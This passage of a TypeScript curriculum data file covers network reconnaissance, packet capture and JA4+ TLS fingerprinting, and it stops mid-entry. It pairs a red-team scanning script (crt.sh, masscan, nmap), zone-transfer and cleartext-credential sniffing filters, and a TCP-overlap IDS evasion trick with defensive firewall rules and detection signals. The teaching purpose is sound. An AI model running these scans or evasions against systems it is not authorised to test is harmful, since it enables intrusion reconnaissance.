import type { Technique } from "@/types/curriculum";

export const stage3Techniques: Technique[] = [
  {
    id: 46,
    slug: "46-passive-active-network-recon",
    stageId: 3,
    title: "Passive & Active Network Reconnaissance",
    type: "Offensive",
    difficulty: "Foundation",
    summary:
      "Find live hosts, open TCP and UDP ports, TLS virtual hosts, and operating system network stacks with passive public data and active probes.",
    mentalModel:
      "Each network service shows itself before login. Public registries and Certificate Transparency (CT) logs give you domain data without contact with the target. Active probes then show host type: packet behavior like initial time to live (TTL), TCP window size, internet control message error rates, and TLS cipher order differs by stack. Recon shows where the real attack surface differs from what defenders assume.",
    instantExamples: {
      small:
        "Querying `crt.sh/?q=%.example.org&output=json` lists `dev-k8s.example.org` from public CT logs -> internal hostname discovered with zero packets sent.",
      tricky:
        "A host drops all ICMP and TCP SYN probes so `nmap -sn 10.10.50.0/24` reports zero hosts, yet `arp-scan --localnet` still reveals its MAC because L2 ARP bypasses host firewalls.",
    },
    standards: [
      "MITRE ATT&CK T1595 (Active Scanning)",
      "MITRE ATT&CK T1596 (Search Open Technical Databases)",
      "MITRE ATT&CK T1046 (Network Service Discovery)",
      "PTES Pre-Engagement & Intelligence Gathering",
    ],
    subtopics: [
      {
        title: "Passive Topology & Certificate Transparency Enumeration",
        explanation:
          "Before transmitting a single probe packet to target infrastructure, operators query RDAP/WHOIS ASN allocations, passive DNS history, and public Certificate Transparency (CT) logs (RFC 6962 / RFC 9162). Every publicly trusted TLS certificate issued for an internal staging subdomain or VPN gateway appears in append-only CT logs within seconds.",
        keyMechanism:
          "Querying crt.sh or CertStream and BGP looking-glass tables maps subdomains, cloud provider IP ranges, and shadow APIs with zero packets touching the target network.",
        example:
          "Issuing a Let's Encrypt cert for `vpn-staging.example.org` writes that FQDN to public CT logs in seconds, where `curl -s 'https://crt.sh/?q=%.example.org&output=json'` harvests it without touching `203.0.113.0/24`.",
      },
      {
        title: "Host Discovery & High-Speed Stateless Scanning",
        explanation:
          "On local Layer 2 broadcast domains, ARP requests bypass host-based ICMP/TCP firewalls because IP routing cannot function without MAC resolution. Across routed Layer 3 perimeters, stateless scanners like Masscan craft custom SYN packets without maintaining OS kernel socket state, sweeping millions of IPs per second before narrowing to Nmap for stateful service verification.",
        keyMechanism:
          "Decoupling transmit and receive threads with raw sockets (AF_PACKET / libpcap) and encoding scan cookies inside TCP sequence numbers allows stateless port sweeps at line rate.",
        example:
          "`masscan 198.51.100.0/24 -p22,443,6443 --rate 500` encodes a scan cookie in each TCP ISN to sweep ports without kernel sockets; on a local VLAN, `arp-scan -I eth0 --localnet` finds firewalled hosts that drop every SYN.",
      },
      {
        title: "Service Banner Grabbing & Active Stack Fingerprinting",
        explanation:
          "Port numbers are non-authoritative hints; accurate enumeration sends protocol-specific probes (HTTP GET, TLS ClientHello, SSH version exchange, SNMPv2c/v3) to identify exact software versions. OS fingerprinting compares responses to malformed TCP flag combinations (SYN+FIN, Xmas, explicit ECN) and IP ID increments against a known signature database.",
        keyMechanism:
          "Nmap -sV and -O measure ISN predictability, TCP options order (MSS, SACK, Timestamp, Window Scale), and ICMP Type 3 error quoting behavior.",
        example:
          "`nmap -sV -O -p 2222 198.51.100.10` ignores the non-standard port, reads `SSH-2.0-OpenSSH_9.6p1`, and matches initial `TTL=64` plus `MSS,SACK,TS,NOP,WScale` options to Linux 6.x.",
      },
      {
        title: "Passive OS & Client Fingerprinting (p0f)",
        explanation:
          "When active probing would trigger IDS thresholds or alert SOC sensors, passive fingerprinting inspects captured SYN packets or SPAN traffic already traversing a choke point. It classifies OS families, NAT sharing, uptime skew, and link encapsulation (MTU/MSS anomalies) without injecting traffic.",
        keyMechanism:
          "Inspecting initial SYN TTL, DF bit, TCP option layout, and initial window size (wsize) identifies client and server stacks strictly from observed wire traffic.",
        example:
          "Observing one inbound SYN with `TTL=128`, `DF=1`, `wsize=64240`, and options `MSS,NOP,WS,NOP,NOP,SACK` lets `p0f -i eth0` label the client as Windows 10/11 without sending a single probe.",
      },
      {
        title: "WHOIS/RDAP, DNS Enumeration & Local ARP Sweeps (arp-scan)",
        explanation:
          "RDAP (the JSON successor to WHOIS) returns registrant organizations, netblocks, and ASNs that bound the authorized scope. DNS enumeration then expands it: NS/MX/TXT records reveal mail and SaaS providers, AXFR attempts test zone-transfer ACLs, and wordlist brute force finds unlisted hosts. Inside a lab VLAN, `arp-scan --localnet` finds every live host in seconds, even hosts that drop ICMP and TCP probes.",
        keyMechanism:
          "`whois -h whois.radb.net -- '-i origin AS64500'`, `dig AXFR example.org @ns1.example.org`, `dnsx -d example.org -w words.txt`, and `arp-scan -I eth0 --localnet` each answer a different scoping question.",
        example:
          "`dig AXFR example.org @ns1.example.org` dumps the full zone if transfer ACLs are open, while `whois -h whois.radb.net -- '-i origin AS64500'` lists every routed CIDR prefix owned by that ASN.",
      },
    ],
    practicalExample: {
      title: "Two-Stage Passive CT Discovery and Targeted Nmap Service Audit",
      scenario:
        "An external red team maps internet-facing assets for target organization example.org while avoiding noisy full-range TCP scans that trip edge rate limiters, then contrasts attacker telemetry with defender-side Nmap baseline verification.",
      vulnerableOrAttack: {
        language: "bash",
        filename: "recon-pipeline.sh",
        code: `# 1. Passive Certificate Transparency + DNS resolution (zero target packets)
curl -s "https://crt.sh/?q=%25.example.org&output=json" \\
  | jq -r '.[].name_value' | sed 's/^\\*\\.//' | sort -u > subdomains.txt

dnsx -l subdomains.txt -a -resp -silent -o live_hosts.txt

# 2. Fast SYN sweep on non-standard ports, followed by targeted Nmap version/TLS probe
awk '{print $NF}' live_hosts.txt | tr -d '[]' | sort -u > target_ips.txt
masscan -iL target_ips.txt -p22,80,443,2375,6443,8080,8443,9200 --rate 500 -oG masscan.gnmap

# 3. Stateful service + script audit only on discovered open ports
PORTS=$(grep "Ports:" masscan.gnmap | grep -oE '[0-9]+/open' | cut -d/ -f1 | sort -u | paste -sd, -)
nmap -sV -sC -Pn -T3 -p "$PORTS" -iL target_ips.txt -oA nmap_verified`,
        annotation:
          "Combines passive CT log harvesting with throttled stateless discovery and targeted stateful Nmap verification to uncover shadow admin ports like Docker 2375 or Kubernetes 6443.",
      },
      hardenedOrDefense: {
        language: "bash",
        filename: "perimeter-self-audit.sh",
        code: `# Defender continuous attack-surface verification & internal CT-leak prevention
# 1. Monitor CT logs for unauthorized or internal hostname leakage via wildcard certs
# 2. Verify only intended ingress ports are reachable from an external vantage point
nmap -Pn -sS --top-ports 1000 --reason -oX baseline_scan.xml 203.0.113.0/24

# Diff current scan against approved port inventory (ndiff exits 1 on drift)
ndiff approved_baseline.xml baseline_scan.xml

# 3. Drop unexpected TCP flag scans and limit ICMP error reflection on Linux edge hosts
nft add rule inet filter input tcp flags '& (fin|syn|rst|ack) == fin|syn' drop
nft add rule inet filter input tcp flags '& (fin|syn|rst|psh|ack|urg) == fin|psh|urg' drop
sysctl -w net.ipv4.icmp_ratelimit=100`,
        annotation:
          "Defenders run scheduled ndiff comparisons against an approved external baseline and drop malformed OS-fingerprinting TCP flag probes at the host firewall.",
      },
      walkthrough: [
        "Query CT logs and resolve A records passively so internal hostnames (such as dev-k8s.example.org) are discovered before sending any probe.",
        "Run Masscan at a controlled packet rate (500 pps) on high-value management ports rather than blasting all 65,535 ports indiscriminately.",
        "Feed only confirmed open ports into Nmap -sV -sC to confirm exact daemon versions and TLS certificate subject alternative names.",
        "On the defensive side, automate ndiff checks and replace internal subdomain certificates with wildcard or private-CA certificates so CT logs stop leaking internal topology.",
      ],
    },
    caveats: [
      {
        title: "Anycast & CDN Fronting Masks Origin Infrastructure",
        detail:
          "Scanning A records behind Cloudflare, Fastly, or CloudFront probes edge PoP proxies rather than origin servers. Accurate perimeter auditing must check historical DNS, SPF/MX records, and direct origin firewall rules allowing only CDN ASN ranges.",
        example:
          "Running `nmap -p 22,443 app.example.org` against Cloudflare IP `104.18.0.10` scans the CDN edge, while an old MX or SPF record (`ip4:198.51.100.44`) reveals the real origin with port `22` exposed.",
      },
      {
        title: "Aggressive Masscan Rates Skew Results via Stateful Firewalls & Drop Buffers",
        detail:
          "High packet rates saturate NAT state tables on home/branch gateways or trigger silent SYN flood drops, producing false negatives. Conversely, TCP proxy/SYN-cookie appliances reply SYN-ACK for all ports, creating false-positive open ports.",
        example:
          "Scanning a branch router at `--rate 100000` fills its NAT table so real port `443` vanishes, whereas a SYN-cookie appliance returns `SYN-ACK` on closed ports `1-65535` and reports every port open.",
      },
      {
        title: "UDP Scanning Relies on Absence of ICMP Unreachable",
        detail:
          "Unlike TCP, UDP has no handshake; rate-limited ICMP Type 3 Code 3 (Port Unreachable) responses cause Nmap -sU to label closed ports as open|filtered unless paired with protocol-specific UDP payloads (DNS, SNMP, NTP, QUIC).",
        example:
          "`nmap -sU -p 161,53 198.51.100.10` marks closed UDP ports `open|filtered` once Linux hits `icmp_ratelimit=1000`, until `-sV` sends an SNMPv2c `GetRequest` or DNS query that elicits an actual app reply.",
      },
    ],
    edgeCases: [
      {
        title: "IPv6 Sparse Address Space Makes Brute-Force Sweeps Infeasible",
        scenario:
          "Enumerating a /64 IPv6 subnet linearly requires scanning 2^64 addresses, rendering traditional Masscan CIDR sweeps impossible.",
        mitigation:
          "Pivot to passive IPv6 discovery via CT logs, AAAA DNS records, ICMPv6 multicast neighbor discovery (ff02::1) on local segments, and SLAAC EUI-64/low-byte pattern prediction.",
        example:
          "A linear CIDR sweep of `2001:db8:abcd::/64` cannot finish in a lifetime, but `ping6 -I eth0 ff02::1` on the local segment or checking `AAAA` records for `::1`, `::53`, and `::80` finds live hosts immediately.",
      },
      {
        title: "Port Knocking & Single Packet Authorization (SPA / fwknop)",
        scenario:
          "Critical SSH or WireGuard jump hosts appear completely closed on all TCP/UDP ports during Nmap scans because packets are dropped until an HMAC-authenticated UDP SPA packet arrives.",
        mitigation:
          "Recognize that SPA hides the service from automated scanners but still requires replay-protected cryptography and out-of-band MFA; verify firewall policy directly during authenticated configuration audits.",
        example:
          "`nmap -Pn -p 22 203.0.113.15` reports `22/tcp filtered` until `fwknop -A tcp/22 -a 198.51.100.5 -D 203.0.113.15` sends one HMAC-signed UDP `62201` packet that opens SSH for 30 seconds.",
      },
      {
        title: "Split-Horizon DNS Exposing Internal IPs via Misconfigured External Resolvers",
        scenario:
          "A publicly reachable authoritative nameserver returns RFC 1918 addresses (10.x, 172.16.x) or leaks zone transfers (AXFR) to unauthenticated clients.",
        mitigation:
          "Enforce strict allow-transfer ACLs (TSIG keys or none), separate internal authoritative DNS zones from external views, and audit zone records regularly.",
        example:
          "Querying `dig @ns1.example.org jira.internal.example.org A` from the public internet returns `10.42.8.15`, leaking internal RFC 1918 subnet numbering without authenticating.",
      },
    ],
    detection: [
      {
        source: "Edge firewall / NetFlow (IPFIX) records",
        signal:
          "One source IP touches more than 100 distinct destination ports or more than 50 distinct internal IPs within 60 seconds with mostly SYN-only or RST-answered flows. Common false positive: approved vulnerability scanners and ASM vendors; allowlist their source ranges by change ticket.",
        example:
          "NetFlow record: `src=198.51.100.77 dst_ports=412 dst_ips=1 tcp_flags=S pkts=412 bytes=24720 window=45s` flags a single-host vertical SYN scan.",
      },
      {
        source: "Suricata / Zeek scan.log and notice.log",
        signal:
          "Zeek `Scan::Port_Scan` or `Scan::Address_Scan` notices, and Suricata ET SCAN rules for Nmap OS probes (SYN+FIN, Xmas, NULL flags, TCP window 1024/2048 with odd options). Malformed-flag packets have almost no benign cause on modern networks.",
        example:
          "Zeek `notice.log`: `note=Scan::Port_Scan src=198.51.100.77 msg=\"scanned 15 unique ports of 203.0.113.10 in 0m12s\"` paired with Suricata `ET SCAN NMAP -sS window 1024`.",
      },
      {
        source: "Authoritative DNS server query logs",
        signal:
          "AXFR/IXFR requests from non-secondary IPs, or a burst of NXDOMAIN answers for dictionary-like labels (more than 200 per minute from one resolver) indicating subdomain brute force.",
        example:
          "BIND query log: `client 198.51.100.77#53112: query: example.org IN AXFR` or `420 NXDOMAIN/min` for `admin1.example.org`, `vpn2.example.org`, and `dev3.example.org`.",
      },
      {
        source: "Certificate Transparency monitor (certstream, crt.sh alerts, Cert Spotter)",
        signal:
          "New certificates naming internal-sounding hosts (`dev-`, `vpn-`, `k8s-`, `staging-`) under owned domains. This is a defender-side signal that passive recon will find that host.",
        example:
          "Cert Spotter webhook: `dns_names=[\"staging-db-admin.example.org\"] issuer=\"Let's Encrypt R10\"` flags a newly leaked internal hostname within minutes of issuance.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Stand up a two-subnet Docker or VM lab with an isolated target host running Nginx, OpenSSH, and a non-standard management port behind nftables, then capture both p0f passive signatures and Masscan/Nmap scans.",
      tools: ["nmap", "masscan", "p0f", "dnsx", "arp-scan", "zeek"],
      verificationSteps: [
        "Run p0f on the target interface while connecting from Linux and Windows/macOS clients and verify initial TTL and TCP option fingerprint differences.",
        "Execute a targeted Masscan sweep followed by Nmap -sV -sC and verify every open port matches an expected service.",
        "Enable nftables malformed-flag drop rules and confirm Nmap -O accuracy degrades while ndiff detects zero unauthorized open ports.",
        "Run `arp-scan --localnet` from a lab VM and confirm it lists a target that blocks all ICMP and TCP probes, proving L2 discovery bypasses host firewalls.",
        "Open a new test port on the target, rerun the defender baseline scan, and confirm `ndiff` exits 1 and reports the drift; confirm Zeek logs a `Scan::Port_Scan` notice for the Nmap sweep.",
      ],
    },
    relatedIds: [47, 48, 51, 54],
  },
  {
    id: 47,
    slug: "47-packet-capture-dpi",
    stageId: 3,
    title: "Packet Capture (PCAP) & Deep Packet Inspection (DPI)",
    type: "Both",
    difficulty: "Foundation",
    summary:
      "Record and read raw network packets with tcpdump, Wireshark, Zeek, and Suricata. Study protocol state, extract payloads, and find C2 beacons.",
    mentalModel:
      "Application and firewall logs are summaries. An attacker can bypass or crash the software that writes them. Raw packets from a network TAP or SPAN port show what truly crossed the wire. Deep Packet Inspection (DPI) splits the work in two: Zeek parses protocols into session metadata, and Suricata matches signatures and behavior. Together they turn brief wire bytes into a lasting forensic record.",
    instantExamples: {
      small:
        "Running `tshark -r egress.pcap --export-objects http,/tmp/out` reassembles a fragmented HTTP stream and writes the attacker's downloaded `update.exe` straight to disk.",
      tricky:
        "A sensor running `tcpdump 'tcp port 445'` on a cloud mirror captures zero SMB packets because the overlay wraps internal SMB inside UDP VXLAN port `4789`.",
    },
    standards: [
      "MITRE D3FEND D3-NTA (Network Traffic Analysis)",
      "MITRE D3FEND D3-NTF (Network Traffic Filtering)",
      "MITRE ATT&CK T1040 (Network Sniffing)",
      "NIST SP 800-94 (IDPS Architecture)",
    ],
    subtopics: [
      {
        title: "Lossless Capture, BPF Filtering & Ring Buffers",
        explanation:
          "At multi-gigabit speeds, naive packet capture drops frames when disk I/O stalls. Production NSM sensors use AF_PACKET TPACKET_V3 or DPDK/PF_RING zero-copy ring buffers, combined with kernel-level Berkeley Packet Filters (BPF) to discard high-volume encrypted media streams before user-space copies.",
        keyMechanism:
          "Kernel BPF bytecode evaluates header offsets on each frame before it is copied into the user-space ring, while tcpdump -C/-W rotates a fixed number of fixed-size pcap files so the disk never fills.",
        example:
          "`tcpdump -i eth0 -nn -s 0 -C 100 -W 10 -w cap.pcap 'not port 443'` filters TLS in kernel BPF before user-space copy and caps disk usage at 1 GB across 10 rotating files.",
      },
      {
        title: "Protocol Dissection & Stream Reassembly (Wireshark / tshark)",
        explanation:
          "TCP segments can arrive out of order, fragmented, or deliberately split across overlapping offsets to evade naive string matching. Dissectors reassemble TCP byte streams by sequence number and decode nested application PDUs (SMB2, Kerberos, HTTP/2, DNS) for file carving and credential extraction.",
        keyMechanism:
          "Display filters (tshark -Y) operate on fully reassembled PDU fields, whereas capture filters (BPF) only inspect fixed L2-L4 header bytes.",
        example:
          "Even when `GET /stage.bin` spans three out-of-order TCP segments, `tshark -r cap.pcap -Y 'http.request.uri contains \"stage.bin\"'` reassembles the stream and extracts the full URI.",
      },
      {
        title: "Metadata-First Network Security Monitoring (Zeek)",
        explanation:
          "Storing full PCAP for weeks is cost-prohibitive at scale. Zeek converts raw traffic into structured, correlated TSV/JSON logs (conn.log, dns.log, http.log, ssl.log, files.log) linked by a deterministic connection UID (uid), retaining months of searchable forensic context in a fraction of PCAP storage.",
        keyMechanism:
          "Dynamic Protocol Detection (DPD) identifies protocols regardless of port number by matching payload grammar rather than trusting well-known ports.",
        example:
          "Pivoting on one UID `uid=C4x9Lm2aK8` across Zeek `conn.log`, `dns.log`, `http.log`, and `files.log` reconstructs the domain lookup, HTTP URI, and carved file SHA-256 without retaining full PCAP.",
      },
      {
        title: "Signature & Anomaly Detection Engines (Suricata)",
        explanation:
          "Suricata combines multi-threaded packet inspection with protocol-aware keywords (http.uri, tls.sni, dns.query, file.magic) to fire real-time alerts or drop packets inline (IPS). Modern rules match normalized protocol buffers rather than raw TCP bytes to resist whitespace and encoding evasion.",
        keyMechanism:
          "Hyperscan / MPM pre-filters candidate packets against thousands of signatures in parallel before running full PCRE and protocol sticky buffers.",
        example:
          "A Suricata rule matching `http.uri; content:\"/gate.php\";` still fires when an attacker splits `/gate.php` across two TCP segments or wraps the body in `Transfer-Encoding: chunked`.",
      },
      {
        title: "Cleartext Credential Exposure Audits",
        explanation:
          "Legacy protocols still send secrets in the clear: HTTP Basic auth, FTP USER/PASS, Telnet, SMTP/IMAP/POP3 AUTH PLAIN without STARTTLS, LDAP simple binds on 389, and SNMPv1/v2c community strings. A defender who captures on a lab segment can prove which services leak credentials and prioritize their migration to TLS or SNMPv3.",
        keyMechanism:
          "`tshark -r lab.pcap -Y 'http.authorization || ftp.request.command == \"PASS\" || ldap.simple || snmp.community'` lists every leaking flow; Zeek `http.log` (username field) and `ftp.log` record the same at scale.",
        example:
          "Running that `tshark` filter on a 5-minute SPAN capture immediately surfaces `Authorization: Basic YWRtaW46UzNjcjN0IQ==` and cleartext LDAP simple-bind passwords on `TCP/389`.",
      },
    ],
    practicalExample: {
      title: "Detecting HTTP C2 Beaconing & Carving Dropped Payloads",
      scenario:
        "An analyst investigates suspected Cobalt Strike or Sliver HTTP beaconing on an internal egress segment using tcpdump capture, Zeek correlation, and a Suricata behavioral rule.",
      vulnerableOrAttack: {
        language: "bash",
        filename: "capture-and-triage.sh",
        code: `# Offensive/forensic test: capture traffic on eth0 with 100MB rotating PCAPs (max 10 files)
tcpdump -i eth0 -nn -s 0 -C 100 -W 10 -w /var/capture/egress.pcap 'not port 443 and not port 22'

# Triage captured PCAP with tshark: find non-standard User-Agents and periodic beacon intervals
tshark -r /var/capture/egress.pcap -Y "http.request" \\
  -T fields -e frame.time_epoch -e ip.src -e ip.dst -e http.host -e http.user_agent -e http.request.uri

# Carve any executable binaries transferred over HTTP directly from PCAP
tshark -r /var/capture/egress.pcap --export-objects http,/tmp/carved_http`,
        annotation:
          "Captures non-TLS traffic with zero snaplen truncation (-s 0), extracts HTTP request timing/headers for beacon jitter analysis, and carves transferred binaries.",
      },
      hardenedOrDefense: {
        language: "yaml",
        filename: "suricata-zeek-config.yaml",
        code: `%YAML 1.1
---
# Suricata 7/8 suricata.yaml snippet + custom rule for suspicious direct-IP HTTP executable pull
af-packet:
  - interface: eth0
    threads: auto
    cluster-type: cluster_flow
    defrag: yes
    tpacket-v3: yes
    ring-size: 204800

app-layer:
  protocols:
    http:
      enabled: yes
    tls:
      enabled: yes
      ja4-fingerprints: yes

# Local Suricata rule (local.rules):
# alert http $HOME_NET any -> $EXTERNAL_NET any (msg:"Outbound HTTP EXE Download to Raw IP"; flow:established,to_server; http.host; bsize:7..15; pcre:"/^\\d{1,3}(\\.\\d{1,3}){3}$/"; file.magic; content:"PE32"; sid:9004701; rev:1;)`,
        annotation:
          "Configures Suricata AF_PACKET TPACKET_V3 with JA4 enabled and inspects normalized http.host and file.magic buffers to detect executable staging over raw IP HTTP.",
      },
      walkthrough: [
        "Deploy a passive network TAP or switch SPAN port and bind Suricata/Zeek with TPACKET_V3 cluster_flow so all packets of a flow land on the same worker thread.",
        "Use tshark or Zeek conn.log to compute inter-arrival time variance across outbound connections, isolating periodic C2 beacons.",
        "Write Suricata sticky-buffer rules (http.host, file.magic) rather than raw payload matches so chunked transfer encoding or gzip compression cannot evade detection.",
        "Retain Zeek JSON logs for 90+ days while keeping rolling PCAP ring buffers (e.g., 24-72 hours via Stenographer or Arkime) for deep retrospective carving.",
      ],
    },
    caveats: [
      {
        title: "Switch SPAN Ports Silently Drop Burst Traffic and Strip VLAN Tags",
        detail:
          "Under saturated links, switches treat SPAN mirroring as lowest-priority traffic and drop packets without notifying the sensor, while some NIC drivers strip 802.1Q tags by default. High-assurance monitoring requires passive optical/copper TAPs and NIC offload disabled (ethtool -K rx off gro off lro off).",
        example:
          "During a 10 Gbps backup burst, a 1 Gbps SPAN port drops 40% of frames silently and strips 802.1Q VLAN ID `20`, leaving Zeek with broken half-streams and missing VLAN context.",
      },
      {
        title: "TCP Segmentation & IP Overlap Evasion",
        detail:
          "Attackers can send overlapping IP fragments or tiny 1-byte TCP segments with differing TTLs so the NIDS reassembles benign bytes while the destination OS reassembles the exploit payload. Accurate DPI requires matching the target OS reassembly policy (e.g., Suricata host-os-policy).",
        example:
          "Sending TCP seq `100` (`GET /safe`, `TTL=3` expiring before the target) plus overlapping seq `100` (`GET /evil`, `TTL=64`) tricks an uncalibrated IDS into reading `/safe` while the host executes `/evil`.",
      },
      {
        title: "Promiscuous Mode Privilege Exposure on Sensors",
        detail:
          "Packet capture sensors ingest untrusted attacker packets as privileged processes; historical vulnerabilities in Wireshark/tcpdump dissectors have yielded RCE. Always run capture daemons unprivileged with CAP_NET_RAW only and isolate sensor management NICs.",
        example:
          "Running `tcpdump` as `root` without `-Z nobody` lets a crafted DNS or SMB packet that hits a dissector memory bug gain a root shell on the capture sensor.",
      },
    ],
    edgeCases: [
      {
        title: "GRE, VXLAN & Geneve Encapsulation Blind Spots",
        scenario:
          "Cloud and SDN east-west overlays wrap internal IPv4/TCP frames inside UDP VXLAN (port 4789) or Geneve (port 6081), causing naive BPF filters like 'tcp port 445' to capture zero SMB traffic.",
        mitigation:
          "Enable tunnel decapsulation in Zeek/Suricata and construct BPF filters that explicitly match inner headers or strip tunnel encapsulation before rule evaluation.",
        example:
          "On an AWS VPC Traffic Mirror (`UDP/4789` VXLAN), `tcpdump 'tcp port 445'` captures zero SMB frames until you match inner offsets or enable `vxlan: enabled: yes` in `suricata.yaml`.",
      },
      {
        title: "Hardware NIC GRO/LRO Coalescing Corrupts Packet Timing & MSS",
        scenario:
          "Generic Receive Offload (GRO) merges multiple incoming TCP segments into synthetic 64KB super-frames before libpcap sees them, breaking MTU checks, TCP fingerprinting, and exact PCAP replay.",
        mitigation:
          "Disable gro, lro, tso, and rxvlan offload on monitoring interfaces via systemd networkd or ethtool at boot.",
        example:
          "With `gro on`, `tcpdump` writes one synthetic `65280`-byte TCP frame instead of 45 `1460`-byte segments, breaking `p0f` MSS checks and `tcpreplay` on 1500-MTU links.",
      },
      {
        title: "Asymmetric Routing Breaks Stateful DPI Stream Assembly",
        scenario:
          "In multi-homed networks, client-to-server packets traverse Router A while server-to-client replies return via Router B, causing a sensor on Link A to see half the TCP handshake and miss HTTP responses.",
        mitigation:
          "Aggregate both directions onto a single sensor via bidirectional TAPs or configure Zeek/Suricata asymmetric-flow tolerances only where physical aggregation is impossible.",
        example:
          "A sensor on Router A sees `SYN` and `GET /payload.exe` (`orig_bytes=182`) while Router B carries `SYN-ACK` and the binary (`resp_bytes=0`), so Suricata `flow:established` never triggers.",
      },
    ],
    detection: [
      {
        source: "Zeek conn.log (beacon analytics, e.g. RITA)",
        signal:
          "Same src/dst pair with 50+ connections per day, inter-arrival standard deviation under 10% of the mean, and near-constant `orig_bytes`. Common false positive: software update agents, NTP, and EDR heartbeats; allowlist by destination domain and signed process.",
        example:
          "Zeek `conn.log` rollup: `id.orig_h=10.20.4.18 id.resp_h=198.51.100.90 count=288 avg_interval=300.1s stddev=4.2s orig_bytes=142` flags a 5-minute C2 beacon.",
      },
      {
        source: "Suricata eve.json (alert, fileinfo, http events)",
        signal:
          "`fileinfo.magic` starting with `PE32` or `ELF` downloaded over HTTP to a raw-IP `http.hostname`, or `http.http_user_agent` values seen on fewer than three hosts fleet-wide.",
        example:
          "Suricata `eve.json`: `{\"event_type\":\"fileinfo\",\"http\":{\"hostname\":\"198.51.100.90\",\"http_user_agent\":\"Go-http-client/1.1\"},\"fileinfo\":{\"magic\":\"PE32+ executable\"}}`.",
      },
      {
        source: "Sensor health: Suricata stats.log / Zeek capture_loss.log",
        signal:
          "`capture.kernel_drops` above 1% of `capture.kernel_packets`, or Zeek `capture_loss` percent above 0.5. Rising loss means the sensor is blind; alert the NSM owner, not the SOC queue.",
        example:
          "Zeek `capture_loss.log`: `peer=worker-1-2 gaps=1420 acks=51000 percent_lost=2.78` or Suricata `capture.kernel_drops=48210` signals the sensor is missing live packets.",
      },
      {
        source: "Zeek http.log / ftp.log / Suricata protocol logs",
        signal:
          "Non-empty `username`/`password` fields in http.log or ftp.log, LDAP simple binds on TCP 389, or SNMPv2c traffic. Each hit is a cleartext credential exposure finding.",
        example:
          "Zeek `ftp.log`: `id.orig_h=10.20.5.12 id.resp_p=21 user=\"svc_backup\" password=\"Winter2026!\"` or `http.log` showing non-empty `username=\"admin\"` on `id.resp_p=80`.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Replay a public malware PCAP (such as Malware-Traffic-Analysis.net) through Zeek and Suricata in a local container, then correlate a Suricata alert back to Zeek conn.log, files.log, and extracted binaries.",
      tools: ["wireshark", "tshark", "zeek", "suricata", "tcpdump"],
      verificationSteps: [
        "Disable NIC offloads on a test interface and capture a multi-protocol session with tcpdump -s 0.",
        "Process the PCAP with Zeek and confirm conn.log, dns.log, and files.log share matching uid values.",
        "Trigger a custom Suricata sticky-buffer rule on the PCAP and verify the exact SHA-256 hash of the carved payload.",
        "Send an HTTP Basic auth request and an FTP login to lab services, then confirm the tshark credential filter and Zeek http.log/ftp.log both expose the cleartext secret; repeat over HTTPS/FTPS and confirm nothing is recovered.",
        "Run `suricata -r` with and without the custom rule loaded and confirm the alert appears only with the rule; then check `stats.log` reports zero kernel drops during the replay.",
      ],
    },
    relatedIds: [46, 48, 52, 98],
  },
  {
    id: 48,
    slug: "48-encrypted-traffic-fingerprinting-ja4",
    stageId: 3,
    title: "Encrypted Traffic Fingerprinting (JA4+ Suite)",
    type: "Defensive",
    difficulty: "Advanced",
    summary:
      "Fingerprint TLS clients (JA4), servers (JA4S), HTTP headers (JA4H), latency (JA4L), TCP stacks (JA4T), SSH (JA4SSH), and DHCP (JA4D) to find C2 and bots without TLS decryption.",
    mentalModel:
      "Encryption hides what is said. It does not hide how client and server set up the channel. Each TLS library, HTTP client, SSH tool, and operating system kernel shows its own clear text preferences: cipher order, ALPN, extensions, TCP options, and packet rhythm. JA4+ sorts volatile values like TLS GREASE into a stable structured fingerprint (a_b_c). Defenders then spot malware C2, headless bots, and TLS interception gaps while end-to-end encryption stays intact.",
    instantExamples: {
      small:
        "A Python script sets `SNI=cdn.example.net` and `ALPN=h2`, yet its `JA4` prefix `t13d1715h2_...` differs from Chrome's `t13d1516h2_...` -> malware client exposed without decrypting TLS.",
      tricky:
        "A Go C2 implant uses `uTLS` to clone Chrome's exact `JA4`, yet its Linux kernel TCP SYN emits `JA4T=64240_2-4-8-1-3_1460_7` on a Windows-only VLAN where real Chrome emits `64240_2-1-3-1-1-4_1460_8`.",
    },
    standards: [
      "FoxIO JA4+ Network Fingerprinting Specification",
      "RFC 8446 (TLS 1.3) & RFC 8701 (GREASE)",
      "RFC 9000 (QUIC Transport)",
      "MITRE D3FEND D3-NTA (Network Traffic Analysis)",
    ],
    subtopics: [
      {
        title: "JA4 & JA4S: Sorting Beyond Chrome Extension Randomization",
        explanation:
          "Older JA3 hashes broke in 2023 when Chromium began randomizing TLS ClientHello extension order on every connection. JA4 solves this by splitting fingerprints into a readable prefix (protocol, TLS version, SNI presence, cipher count, extension count, ALPN) followed by sorted SHA-256 prefixes of ciphers and extensions.",
        keyMechanism:
          "Stripping RFC 8701 GREASE values and sorting ciphers/extensions lexicographically keeps JA4 stable across randomized browser ClientHellos while pinning malware libraries.",
        example:
          "Two back-to-back Chrome 130 handshakes shuffle TLS extensions and produce two different MD5 `JA3` hashes, but both sort to the exact same `JA4`: `t13d1516h2_8daaf6152771_e5627efa2ab1`.",
      },
      {
        title: "JA4T / JA4TS & JA4L: Catching Spoofed Stacks and Physical Distance",
        explanation:
          "Advanced C2 frameworks (like uTLS-equipped implants) mimic Chrome's TLS ClientHello to copy a browser JA4. Defenders defeat this by correlating JA4 with JA4T (TCP SYN window size, options, MSS, window scale) and JA4L (speed-of-light RTT latency triangulation between SYN, SYN-ACK, and ACK).",
        keyMechanism:
          "A connection claiming a Chrome JA4 on macOS while presenting a Go/Linux JA4T TCP stack or anomalous JA4L hop latency exposes spoofed TLS impersonation or proxy relaying.",
        example:
          "A client claiming a local US Chrome session shows Linux `JA4T` plus `JA4L` server-side SYN-ACK-to-ACK latency of `185ms` (~18,000 km round trip), revealing an overseas SOCKS relay.",
      },
      {
        title: "JA4H & JA4SSH: Post-Decryption HTTP & Encrypted Tunnel Behavior",
        explanation:
          "At TLS-terminating reverse proxies, JA4H fingerprints HTTP method, version, cookie presence, header count, language, and header ordering to spot automated scrapers claiming browser User-Agents. Inside encrypted SSH channels, JA4SSH tracks packet size modes and ACK/client/server packet ratios over 200-packet windows to distinguish interactive shells from SCP file transfers or SOCKS tunnels.",
        keyMechanism:
          "JA4SSH distinguishes reverse SSH SOCKS proxies and port forwards from interactive terminal sessions solely via encrypted packet-size distributions and directional ratios.",
        example:
